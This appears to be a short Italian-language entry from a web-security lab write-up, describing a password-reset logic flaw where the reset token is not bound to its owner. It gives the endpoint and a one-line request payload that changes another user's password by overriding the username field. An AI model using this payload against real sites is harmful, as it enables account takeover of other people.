### 03 - Logica difettosa nel reset della password
* **Endpoint:** `POST /forgot-password` -> **Difetto:** Il token di reset (`temp-forgot-password-token`) non viene associato al proprietario, permettendo di sovrascrivere `username` nel body -> **Payload:** `temp-forgot-password-token=<TOKEN>&username=carlos&new-password-1=peter&new-password-2=peter`
